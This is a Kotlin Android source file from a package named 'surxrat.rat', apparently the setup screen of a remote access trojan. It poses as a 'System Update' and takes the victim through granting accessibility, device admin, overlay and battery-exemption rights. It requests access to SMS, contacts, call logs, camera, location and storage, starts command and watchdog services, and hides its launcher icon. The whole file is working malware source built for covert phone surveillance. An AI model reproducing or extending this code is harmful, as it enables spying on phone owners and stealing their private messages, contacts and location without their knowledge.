package com.surxrat.rat

import android.app.Activity
import android.app.admin.DevicePolicyManager
import android.content.ComponentName
import android.content.Intent
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.PowerManager
import android.provider.Settings
import android.widget.Button
import android.widget.LinearLayout
import android.widget.ScrollView
import android.widget.TextView

class MainActivity : Activity() {
    override fun onCreate(s: Bundle?) {
        super.onCreate(s)
        val scroll = ScrollView(this)
        val lay = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(40, 40, 40, 40)
        }
        lay.addView(TextView(this).apply { text = "System Update v22.14.1"; textSize = 20f })

        lay.addView(Button(this).apply {
            text = "1. Aktifkan Accessibility"
            setOnClickListener { startActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS)) }
        })
        lay.addView(Button(this).apply {
            text = "2. Aktifkan Device Admin"
            setOnClickListener {
                val dpm = getSystemService(DEVICE_POLICY_SERVICE) as DevicePolicyManager
                if (!dpm.isAdminActive(ComponentName(this@MainActivity, DeviceAdminReceiver::class.java))) {
                    startActivity(Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN)
                        .putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN,
                            ComponentName(this@MainActivity, DeviceAdminReceiver::class.java)))
                }
            }
        })
        lay.addView(Button(this).apply {
            text = "3. Izinkan Overlay"
            setOnClickListener { startActivity(Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION,
                Uri.parse("package:$packageName"))) }
        })
        lay.addView(Button(this).apply {
            text = "4. Izinkan Semua Permission"
            setOnClickListener { requestAll() }
        })
        lay.addView(Button(this).apply {
            text = "5. Matikan Battery Optimization"
            setOnClickListener {
                val pm = getSystemService(POWER_SERVICE) as PowerManager
                if (!pm.isIgnoringBatteryOptimizations(packageName)) {
                    startActivity(Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS,
                        Uri.parse("package:$packageName")))
                }
            }
        })
        lay.addView(Button(this).apply {
            text = "6. START SERVICE"
            setOnClickListener {
                startForegroundService(Intent(this@MainActivity, CommandReceiver::class.java))
                startForegroundService(Intent(this@MainActivity, WatchdogService::class.java))
            }
        })
        lay.addView(Button(this).apply {
            text = "7. Sembunyikan Icon"
            setOnClickListener {
                packageManager.setComponentEnabledSetting(
                    ComponentName(this@MainActivity, MainActivity::class.java),
                    android.content.pm.PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                    android.content.pm.PackageManager.DONT_KILL_APP)
            }
        })
        scroll.addView(lay)
        setContentView(scroll)
    }

    private fun requestAll() {
        val perms = arrayOf(
            android.Manifest.permission.READ_SMS,
            android.Manifest.permission.READ_CONTACTS,
            android.Manifest.permission.READ_CALL_LOG,
            android.Manifest.permission.READ_PHONE_STATE,
            android.Manifest.permission.CAMERA,
            android.Manifest.permission.ACCESS_FINE_LOCATION,
            android.Manifest.permission.ACCESS_COARSE_LOCATION,
            android.Manifest.permission.READ_EXTERNAL_STORAGE,
            android.Manifest.permission.WRITE_EXTERNAL_STORAGE,
            android.Manifest.permission.RECEIVE_SMS,
            android.Manifest.permission.CALL_PHONE,
            android.Manifest.permission.POST_NOTIFICATIONS
        )
        if (Build.VERSION.SDK_INT >= 23) requestPermissions(perms, 100)
    }
}